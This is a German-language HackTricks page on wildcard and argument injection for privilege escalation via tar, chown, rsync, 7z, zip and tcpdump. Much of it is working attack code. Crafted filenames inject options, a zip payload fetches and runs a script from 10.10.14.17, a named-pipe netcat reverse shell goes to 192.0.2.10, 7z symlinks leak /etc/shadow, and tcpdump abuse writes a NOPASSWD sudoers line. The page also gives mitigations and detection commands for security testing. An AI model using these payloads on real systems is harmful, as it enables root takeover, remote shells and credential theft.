# <span class="translation-source-anchor" id="wildcards-spare-tricks"></span>Tricks mit Platzhaltern

{{#include ../../banners/hacktricks-training.md}}

> Wildcard-Injection (auch *Glob* genannt) **Argumentinjektion** tritt auf, wenn ein privilegiertes Skript ein Unix-Programm wie `tar`, `chown`, `rsync`, `zip`, `7z`, … mit einem nicht in Anführungszeichen gesetzten Platzhalter wie `*` ausführt.  
> Da die Shell den Platzhalter **vor** der Ausführung des Programms expandiert, kann ein Angreifer, der Dateien im Arbeitsverzeichnis erstellen kann, Dateinamen mit einem vorangestellten `-` erzeugen, sodass sie als **Optionen statt als Daten** interpretiert werden, und so beliebige Flags oder sogar Befehle einschleusen.<sup>[[6]](#references)</sup>
> Diese Seite stellt nützliche Techniken und aktuelle Forschungsergebnisse bis 2026 zusammen.

Informationen zur Suche nach privilegierten Jobs finden Sie unter [Cron und systemd-Timer](../processes-crontab-systemd-dbus/cron-and-systemd-timers.md). Informationen zu rsync-spezifischen Daemon-Angriffsflächen finden Sie unter [Penetrationstests für rsync](../../network-services-pentesting/873-pentesting-rsync.md).

## <span class="translation-source-anchor" id="chown--chmod"></span>Besitzer ändern / Zugriffsrechte ändern

Mit der Flag `--reference` lässt sich **der Besitzer/die Gruppe oder die Berechtigungsbits aus einer Referenzdatei übernehmen** , wenn ein wie eine Option aussehender Dateiname durch einen Platzhalter expandiert wird.<sup>[[6]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
# attacker-controlled directory
touch -- .drf.php
chmod 777 -- .drf.php
touch -- "--reference=.drf.php"   # ← filename becomes an argument
```

Wenn root später etwa Folgendes ausführt:

```bash
chown -R alice:alice *.php
chmod -R 644 *.php
```

Das expandierte `--reference=.drf.php` setzt den explizit angegebenen Besitzer bzw. Modus außer Kraft, sodass passende Dateien die Metadaten von `.drf.php` übernehmen (und mit der obigen Konfiguration für den Angreifer beschreibbar werden).<sup>[[6]](#references)</sup>

Prüfen Sie das gesamte privilegierte Hilfsprogramm, nicht nur die `chown`-Zeile. Eine Änderung des Besitzers kann die Setuid- oder Setgid-Bits löschen; [POSIX überlässt den privilegierten Fall der Implementierung](https://pubs.opengroup.org/onlinepubs/9699919799.2013edition/functions/chown.html). Ein späteres `chmod` im selben Auftrag kann diese Bits für zuvor ausgewählte Dateien wiederherstellen und damit das Ergebnis verändern. Prüfen Sie die tatsächliche Befehlsreihenfolge, das beschreibbare Verzeichnis des Glob-Musters, das betroffene Datei- und Linkverhalten, den resultierenden Besitzer und Modus sowie, ob das Dateisystem Setuid-Bits berücksichtigt, bevor Sie dies als ausführbaren Privilegienpfad einstufen. Bei einem nicht einsehbaren Hilfsprogramm bleiben diese Schritte unbekannt.

*PoC und Tool*: [`wildpwn`](https://github.com/localh0t/wildpwn) (kombinierter Angriff).<sup>[[7]](#references)</sup>
Weitere Einzelheiten finden Sie auch im klassischen DefenseCode-Paper.<sup>[[6]](#references)</sup>

---

## <span class="translation-source-anchor" id="gnu-cp-in-a-privileged-script"></span>GNU `cp` in einem privilegierten Skript

Prüfen Sie ein als root ausgeführtes Skript, das mit einem einfachen Glob-Muster aus dem vom Aufrufer ausgewählten Arbeitsverzeichnis kopiert, etwa mit `cp .version * /etc/app/staged/`, wenn ein Benutzer mit geringeren Rechten dort Dateinamen anlegen kann. GNU `cp` kann einen mit einem Bindestrich beginnenden Dateinamen, der durch `*` expandiert wurde, als Option interpretieren. Mit der Option `--preserve=mode` können die Modusbits der Quelldatei bei einer neuen Kopie erhalten bleiben, und `--target-directory` kann das Kopierziel ändern. Beide Auswirkungen müssen anhand des konkreten Skriptzweigs, des Zielzustands, der effektiven Berechtigungen, der Dateisystemrichtlinien und des Verhaltens von GNU `cp` überprüft werden; der Text einer sudo-Regel oder eines Skripts allein beweist keine Rechteausweitung. Wenn den Operanden `./` vorangestellt wird oder die Optionsauswertung mit `--` beendet wird, verhindert das bei GNU `cp` diese Interpretation führender Bindestriche ([GNU-Coreutils-FAQ](https://www.gnu.org/software/coreutils/faq/coreutils-faq.html), [`cp`-Handbuch](https://www.gnu.org/software/coreutils/manual/html_node/cp-invocation.html)).

---

## tar

### GNU tar

Führen Sie beliebige Befehle aus, indem Sie die Funktion **checkpoint** von GNU tar und Checkpoint-Aktionen ausnutzen.<sup>[[10]](#references)</sup>

```bash
# attacker-controlled directory
echo 'echo pwned > /tmp/pwn' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

Sobald root beispielsweise `tar -czf /root/backup.tgz *` ausführt, wird `shell.sh` als root ausgeführt.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="bsdtar--macos-compressor-override-caveat"></span>bsdtar / Besonderheit beim Überschreiben des Kompressors unter macOS

Das standardmäßige `tar` in neueren macOS-Versionen (auf Basis von `libarchive`) stellt die *nicht* GNU-tar-Schnittstelle `--checkpoint` bereit, aber bsdtar dokumentiert **--use-compress-program** zur Auswahl eines externen Kompressors.<sup>[[11]](#references)</sup>

```bash
# macOS example
touch -- "--use-compress-program=sh"
```
Wenn ein privilegiertes Skript `tar -cf backup.tar *` ausführt, wird dadurch über das `PATH` des Opfers `sh` ausgewählt und bsdtar startet es als Kompressor.<sup>[[11]](#references)</sup> Das beweist eine Optionsinjektion, ist aber für sich genommen keine zuverlässige Primitive für beliebige Codeausführung: Ein durch einen Platzhalter erzeugter Dateiname kann kein `/` enthalten, und bsdtar übergibt Archivdaten statt eines vom Angreifer ausgewählten Shell-Befehls. Codeausführung erfordert zusätzlich eine kontrollierbare ausführbare Datei, die über `PATH` aufgelöst wird, oder einen anderen Argumentkanal, mit dem sich ein geeignetes Programm angeben lässt.

---

## rsync

Mit `rsync` lassen sich die Remote-Shell oder die Remote-Binärdatei über Befehlszeilenoptionen wie `-e` und `--rsync-path` überschreiben.<sup>[[12]](#references)</sup>

```bash
# attacker-controlled directory
touch -- "-e sh shell.sh"        # -e <cmd> => use <cmd> instead of ssh
```

Wenn root das Verzeichnis später mit `rsync -az * backup:/srv/` archiviert, kann die eingeschleuste Option über den Remote-Shell-Mechanismus eine Shell starten.<sup>[[7]](#references)[[12]](#references)</sup>

*PoC*: [`wildpwn`](https://github.com/localh0t/wildpwn) (Modus `rsync`).

---

## 7-Zip / 7z / 7za

Selbst wenn das privilegierte Skript den Platzhalter *vorsichtshalber* mit `--` voranstellt (um die Optionsauswertung zu beenden), akzeptiert die 7-Zip-Befehlszeile **Dateilisten** , wenn dem Dateinamen `@` vorangestellt wird. In Kombination mit einem Symlink ermöglicht das die *Exfiltration beliebiger Dateien*.<sup>[[13]](#references)</sup>

```bash
# directory writable by low-priv user
cd /path/controlled
ln -s /etc/shadow   root.txt      # file we want to read
touch @root.txt                  # tells 7z to use root.txt as file list
```

Wenn root beispielsweise Folgendes ausführt:

```bash
7za a /backup/`date +%F`.7z -t7z -snl -- *
```

versucht 7-Zip, `root.txt` (→ `/etc/shadow`) als Dateiliste einzulesen, bricht dann ab und **gibt den Inhalt auf stderr aus**.<sup>[[13]](#references)</sup>

Das funktioniert auch mit `-- *`, da die 7-Zip-Befehlszeile ausdrücklich sowohl reguläre Dateinamen als auch `@listfiles` als Positionsargumente akzeptiert. Ein wörtlicher Dateiname wie `@root.txt` wird daher weiterhin speziell behandelt.<sup>[[13]](#references)</sup>

---

## zip

### <span class="translation-source-anchor" id="archive-name-injection-in-info-zip-zip--t"></span>Archivnamen-Injection in Info-ZIP `zip -T`

Eine separate Angriffsfläche entsteht, wenn ein privilegierter Wrapper **ein Archiv mit einem vom Angreifer gewählten Namen testet** und dazu `zip -T` verwendet – selbst wenn der Wrapper den Namen als ein einziges, in Anführungszeichen gesetztes Argument übergibt und `*` niemals expandiert. Betroffene Unix-Versionen von Info-ZIP interpolieren den Archivpfad in den Befehl, mit dem das Testprogramm aufgerufen wird. Shell-Metazeichen im **Dateinamen** des Archivs – nicht in einem Archiveintrag und auch nicht in einer injizierten `-TT`-Option – können dann mit der Identität des Wrappers ausgeführt werden.<sup>[[19]](#references)[[20]](#references)</sup>

Prüfen Sie den Patch-Status des installierten Pakets: Debian hat dies in `zip` 3.0-16 behoben, und Hersteller-Backports können eine andere Versionsnummer haben. Der `zip`-Build von macOS war vom ursprünglichen Bericht nicht betroffen.<sup>[[19]](#references)[[21]](#references)</sup>

In einem temporären Testverzeichnis auf einem betroffenen Build erstellt diese harmlose Probe ein Archiv, dessen Dateiname wörtlich Shell-Syntax enthält, und lässt es anschließend mit `zip -T` testen. Die Markierungsdatei zeigt, dass der Testbefehl von einer Shell interpretiert wurde; dazu ist **keine** Kontrolle über den Inhalt des Archivs erforderlich, abgesehen davon, ein gültiges Archiv zu erstellen.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
printf 'test\n' > input.txt
zip "';id >marker;'.zip" input.txt
zip -T "';id >marker;'.zip"
cat marker
```

### <span class="translation-source-anchor" id="option-looking-member-filenames"></span>Mit Optionen verwechselbare Mitgliedsdateinamen

Zwei weitere praktische Grundformen existieren, wenn eine Anwendung benutzergesteuerte Dateinamen an `zip` übergibt (entweder über einen Platzhalter oder indem sie Namen ohne `--` aufzählt). Dafür müssen die als *Mitglieder* übergebenen Argumente kontrolliert werden, nicht der Archivpfad.<sup>[[2]](#references)[[3]](#references)</sup>

- RCE über Test-Hook: Mit `-T` wird „Archiv testen“ aktiviert, und `-TT <cmd>` ersetzt das Testprogramm durch ein beliebiges Programm (Langform: `--unzip-command <cmd>`). Wenn sich Dateinamen mit vorangestelltem `-` einschleusen lassen, verteile die Optionen auf mehrere Dateinamen, damit die Kurzoptionsauswertung funktioniert.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
# Attacker-controlled filenames (e.g., in an upload directory)
# 1) A file literally named: -T
# 2) A file named: -TT wget 10.10.14.17 -O s.sh; bash s.sh; echo x
# 3) Any benign file to include (e.g., data.pcap)
# When the privileged code runs: zip out.zip <files...>
# zip will execute: wget 10.10.14.17 -O s.sh; bash s.sh; echo x
```

Hinweise
- Versuche NICHT, einen einzelnen Dateinamen wie `'-T -TT <cmd>'` zu verwenden — Kurzoptionen werden Zeichen für Zeichen ausgewertet, und das schlägt fehl. Verwende wie gezeigt separate Tokens.<sup>[[3]](#references)</sup>
- Wenn die Anwendung Schrägstriche aus Dateinamen entfernt, rufe einen nackten Host/eine nackte IP-Adresse ab (Standardpfad `/index.html`), speichere die Datei mit `-O` lokal und führe sie dann aus.<sup>[[3]](#references)</sup>
- Mit `-sc` (verarbeitete argv anzeigen) oder `-h2` (weitere Hilfe) kannst du die Auswertung nachvollziehen und sehen, wie deine Tokens verarbeitet werden.<sup>[[3]](#references)</sup>

Beispiel (lokales Verhalten mit zip 3.0).<sup>[[3]](#references)</sup>

```bash
zip test.zip -T '-TT wget 10.10.14.17/shell.sh' test.pcap    # fails to parse
zip test.zip -T '-TT wget 10.10.14.17 -O s.sh; bash s.sh' test.pcap  # runs wget + bash
```

- Datenexfiltration/-verlust: Wenn die Webschicht stdout/stderr von `zip` ausgibt (häufig bei einfachen Wrappern), werden eingeschleuste Optionen wie `--help` oder Fehler aufgrund ungültiger Optionen in der HTTP-Antwort sichtbar. Das bestätigt die Befehlszeileninjektion und erleichtert die Anpassung der Payload.<sup>[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="additional-option-injection-candidates"></span>Weitere Kandidaten für Optionsinjektionen

Wenn ein privilegierter Wrapper ein beschreibbares Verzeichnis mit einem Platzhalter erweitert, lohnt es sich, diese dokumentierten Options-Hooks zu prüfen.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

| Binärdatei | Auszunutzende Option | Auswirkung |
| --- | --- | --- |
| `flock` | `-c <cmd>` | Eine Befehlszeichenfolge an eine Shell übergeben |
| `git`   | `-c core.sshCommand=<cmd>` | `<cmd>` statt SSH für Git-Fetches und -Pushes verwenden |
| `scp`   | `-S <program>` | Ein alternatives SSH-kompatibles Verbindungsprogramm verwenden |

Diese primitiven Angriffsvektoren sind nützliche Prüfpunkte neben den Klassikern *tar/rsync/zip* .

---

## <span class="translation-source-anchor" id="hunting-vulnerable-wrappers-and-jobs"></span>Nach anfälligen Wrappern und Jobs suchen

Aktuelle Fallstudien und Erkennungshinweise zeigen, dass Wildcard-/argv-Injektionen längst nicht mehr nur ein Problem von **cron + tar** sind.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup> Dieselbe Fehlerklasse tritt immer wieder auf bei:

- Webfunktionen, die „alles als ZIP/TAR herunterladen“ und dabei von Angreifern kontrollierte Upload-Verzeichnisse verwenden
- Debug-Shells von Anbietern oder Appliances, die einen **tcpdump** -Wrapper mit vom Angreifer kontrollierbaren Dateinamen-/Filterfeldern bereitstellen
- Sicherungs- oder Rotationsjobs, die `tar`, `rsync`, `7z`, `zip`, `chown` oder `chmod` auf beschreibbaren Verzeichnissen ausführen

Nützliche Befehle zur ersten Analyse (der `pspy`-Aufruf verwendet die dokumentierten Optionen für Prozess-/Dateiereignisse und Intervalle).<sup>[[14]](#references)</sup>

```bash
# Hunt for interesting binaries fed with globs or positional user data
rg -n --hidden --follow \
  '(tar|bsdtar|rsync|zip|7z|7za|chown|chmod|tcpdump).*(\*|\$@|\$\*)' \
  /etc /opt /usr/local /srv 2>/dev/null

# Watch real argv during cron/systemd execution
pspy64 -pf -i 1000 | rg 'tar|rsync|zip|7z|tcpdump|chown|chmod'

# Sudoers rules that constrain one argument but still allow extra flags
sudo -l
rg -n 'tcpdump|zip|tar|rsync' /etc/sudoers /etc/sudoers.d 2>/dev/null
```

Schnelle Faustregeln:

- `-- *` ist für viele GNU-Tools eine gute Abhilfe, aber **nicht** für `7z`/`7za`, da `@listfiles` separat verarbeitet werden.<sup>[[13]](#references)</sup>
- Achten Sie bei `zip` auf Wrapper, die benutzergesteuerte Dateinamen direkt aufzählen; die Aufteilung kurzer Optionen (`-T` + `-TT <cmd>`) funktioniert auch ohne Shell-Glob.<sup>[[2]](#references)[[3]](#references)</sup>
- Achten Sie bei `tcpdump` besonders auf Wrapper, bei denen Sie die **Ausgabedateinamen**, **Rotationseinstellungen** oder Argumente für die **Wiedergabe von Aufzeichnungsdateien** kontrollieren können.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="tcpdump-rotation-hooks--g-w-z-rce-via-argv-injection-in-wrappers"></span>tcpdump-Rotations-Hooks (-G/-W/-z): RCE durch argv-Injektion in Wrappern

Wenn eine eingeschränkte Shell oder ein Wrapper eines Anbieters eine `tcpdump`-Befehlszeile durch Verketten benutzergesteuerter Felder (z. B. eines Parameters für den „Dateinamen“) ohne strikte Maskierung und Validierung zusammenstellt, können Sie zusätzliche `tcpdump`-Flags einschleusen. Die Kombination aus `-G` (zeitbasierte Rotation), `-W` (Begrenzung der Dateianzahl) und `-z <cmd>` (Befehl nach der Rotation) ermöglicht die Ausführung beliebiger Befehle als der Benutzer, der tcpdump ausführt (auf Appliances häufig root).<sup>[[1]](#references)[[4]](#references)[[18]](#references)</sup>

Preconditions:

- Sie können `argv` beeinflussen, das an `tcpdump` übergeben wird (z. B. über einen Wrapper wie `/debug/tcpdump --filter=... --file-name=<HERE>`).<sup>[[4]](#references)[[18]](#references)</sup>
- Der Wrapper bereinigt weder Leerzeichen noch mit `-` beginnende Tokens im Dateinamenfeld.<sup>[[4]](#references)</sup>

Klassischer PoC (führt ein Reverse-Shell-Skript aus einem beschreibbaren Pfad aus).<sup>[[4]](#references)[[18]](#references)</sup>

```sh
# Reverse shell payload saved on the device (e.g., USB, tmpfs)
cat > /mnt/disk1_1/rce.sh <<'EOF'
#!/bin/sh
rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.10 4444 >/tmp/f
EOF
chmod +x /mnt/disk1_1/rce.sh

# Inject additional tcpdump flags via the unsafe "file name" field
/debug/tcpdump --filter="udp port 1234" \
  --file-name="test -i any -W 1 -G 1 -z /mnt/disk1_1/rce.sh"

# On the attacker host
nc -6 -lvnp 4444 &
# Then send any packet that matches the BPF to force a rotation
printf x | nc -u -6 [victim_ipv6] 1234
```

Details:

- `-G 1` rotiert jede Sekunde, und `-W 1` beendet den Vorgang nach einer rotierten Datei; vor der Rotation muss ein passendes Paket aufgezeichnet werden.<sup>[[18]](#references)</sup>
- `-z <cmd>` führt den Befehl nach der Rotation einmal pro Rotation aus und übergibt den Pfad der geschlossenen Speicherdatei als Argument; stelle sicher, dass die Argumentverarbeitung des Skripts/Interpreters zu deiner Payload passt.<sup>[[18]](#references)</sup>

Varianten ohne Wechseldatenträger:

- Wenn du über eine andere Möglichkeit zum Schreiben von Dateien verfügst (z. B. einen separaten Befehls-Wrapper, der eine Ausgabeumleitung zulässt), lege dein Skript an einem bekannten Pfad ab und löse `-z /path/script.sh` aus; lass das Skript bei Bedarf selbst `/bin/sh` aufrufen.<sup>[[18]](#references)</sup>
- Wenn ein Hersteller-Wrapper die Wahl des Rotationspfads ermöglicht, prüfe diese Pfadsteuerung nur in Kombination mit einem Befehl nach der Rotation, der dessen Speicherdatei-Argument interpretiert; die Pfadsteuerung allein führt keinen Dateiinhalt aus.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="sudoers-tcpdump-with-wildcardsadditional-args--arbitrary-writeread-and-root"></span>sudoers: tcpdump mit Platzhaltern/zusätzlichen Argumenten → beliebiges Schreiben/Lesen und Root-Rechte

Beispiel für ein fehlerhaftes sudoers-Muster:<sup>[[3]](#references)</sup>

```text
(ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<GUID-PATTERN> -F/var/cache/captures/filter.<GUID-PATTERN>
```

Die Regel lässt mehrere Optionen zu, die vom dokumentierten Parser von tcpdump unterstützt werden:<sup>[[3]](#references)[[18]](#references)</sup>
- Das `*`-Muster und die großzügigen Muster beschränken nur das erste `-w`-Argument. `tcpdump` akzeptiert mehrere `-w`-Optionen; die letzte ist maßgeblich.<sup>[[3]](#references)[[18]](#references)</sup>
- Die Regel legt keine anderen Optionen fest, daher sind `-Z`, `-r`, `-V` usw. zulässig.<sup>[[3]](#references)[[18]](#references)</sup>

Die relevanten Möglichkeiten sind unten dokumentiert.<sup>[[3]](#references)[[18]](#references)</sup>
- Zielpfad mit einem zweiten `-w` überschreiben (das erste erfüllt nur die sudoers-Regel).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ \
  -w /dev/shm/out.pcap \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Mit Pfadüberquerung im ersten `-w` aus dem eingeschränkten Verzeichnisbaum ausbrechen.<sup>[[3]](#references)</sup>

```bash
sudo tcpdump -c10 \
  -w/var/cache/captures/a/../../../../dev/shm/out \
  -F/var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Mit `-Z root` den Eigentümer der Ausgabedatei festlegen (erstellt root-eigene Dateien an beliebigen Orten).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -w /dev/shm/root-owned \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- PCAP-strukturiertes Schreiben durch erneutes Abspielen einer präparierten Aufzeichnung mit `-r`. Die Ausgabe von `-w` enthält binäre PCAP-Header und eignet sich daher **nicht** für beliebige Schreibvorgänge mit exakt vorgegebenen Bytes. Ein textbasierter Verbraucher wie sudoers akzeptiert möglicherweise trotzdem eine spätere Payload-Zeile, obwohl er den Header als ungültige Syntax zurückweist; überprüfen Sie dieses Verhalten des Verbrauchers, bevor Sie sich auf den Schreibvorgang verlassen.<sup>[[3]](#references)[[18]](#references)</sup>

<details>
<summary>Eine PCAP-Datei mit einer eingebetteten sudoers-Zeile erneut abspielen</summary>

```bash
# On attacker box: craft a UDP packet stream that carries the target line
printf '\n\nfritz ALL=(ALL:ALL) NOPASSWD: ALL\n' > sudoers
sudo tcpdump -w sudoers.pcap -c10 -i lo -A udp port 9001 &
cat sudoers | nc -u 127.0.0.1 9001; kill %1

# On victim (sudoers rule allows tcpdump as above)
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -r sudoers.pcap -w /etc/sudoers.d/1111-aaaa \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
# The output begins with PCAP bytes; validate the target parser before using it.
```

</details>

- Beliebige Dateien lesen/geheime Daten offenlegen mit `-V <file>` (interpretiert eine Liste von Speicherdateien). Fehlermeldungen geben häufig Zeilen aus und legen so Inhalte offen.<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -V /root/root.txt \
  -w /tmp/dummy \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

---



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [GTFOBins – tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [2] [GTFOBins – zip](https://gtfobins.github.io/gtfobins/zip/)
- [3] [0xdf – HTB Dump: Zip-Argument-Injection zu RCE + Fehlkonfiguration von tcpdump sudo zur Rechteausweitung](https://0xdf.gitlab.io/2025/11/04/htb-dump.html)
- [4] [FiberGateway GR241AG – vollständige Exploit-Kette](https://r0ny.net/FiberGateway-GR241AG-Full-Exploit-Chain/)
- [5] [Elastic – Potenzielle Shell durch Platzhalter-Injection erkannt](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-20-potential-shell-via-wildcard-injection-detected.html)
- [6] [Zurück in die Zukunft: Unix-Platzhalter außer Kontrolle (DefenseCode)](https://www.exploit-db.com/papers/33930)
- [7] [wildpwn](https://github.com/localh0t/wildpwn)
- [8] [GNU-Coreutils-Aufruf `chown`](https://www.gnu.org/software/coreutils/manual/html_node/chown-invocation.html)
- [9] [GNU-Coreutils-Aufruf `chmod`](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)
- [10] [GNU-tar-Prüfpunkte](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)
- [11] [bsdtar(1)-Handbuch](https://man.freebsd.org/cgi/man.cgi?query=bsdtar&sektion=1)
- [12] [rsync(1)-Handbuch](https://download.samba.org/pub/rsync/rsync.1)
- [13] [7-Zip-Befehlszeilensyntax](https://7-zip.opensource.jp/chm/cmdline/syntax.htm)
- [14] [pspy](https://github.com/DominicBreuker/pspy)
- [15] [flock(1)-Handbuch](https://kernel.googlesource.com/pub/scm/utils/util-linux/util-linux/+/refs/tags/v2.41.1/sys-utils/flock.1.adoc)
- [16] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [17] [OpenBSD-`scp`-Handbuch](https://man.openbsd.org/scp)
- [18] [tcpdump(8)-Handbuch](https://man7.org/linux/man-pages/man8/tcpdump.8.html)
- [19] [Harry Sintonen – Info-ZIP: Befehlsinjektion über die Testoption](https://sintonen.fi/advisories/infozip-test-option-command-injection.txt)
- [20] [oss-security – Offenlegung einer Befehlsinjektion über die Testoption von Info-ZIP](https://www.openwall.com/lists/oss-security/2026/08/14/1)
- [21] [Debian – Behebung einer Befehlsinjektion in Info-ZIP](https://sources.debian.org/data/main/z/zip/3.0-16/debian/patches/fix-command-injection.patch)
{{#include ../../banners/hacktricks-training.md}}
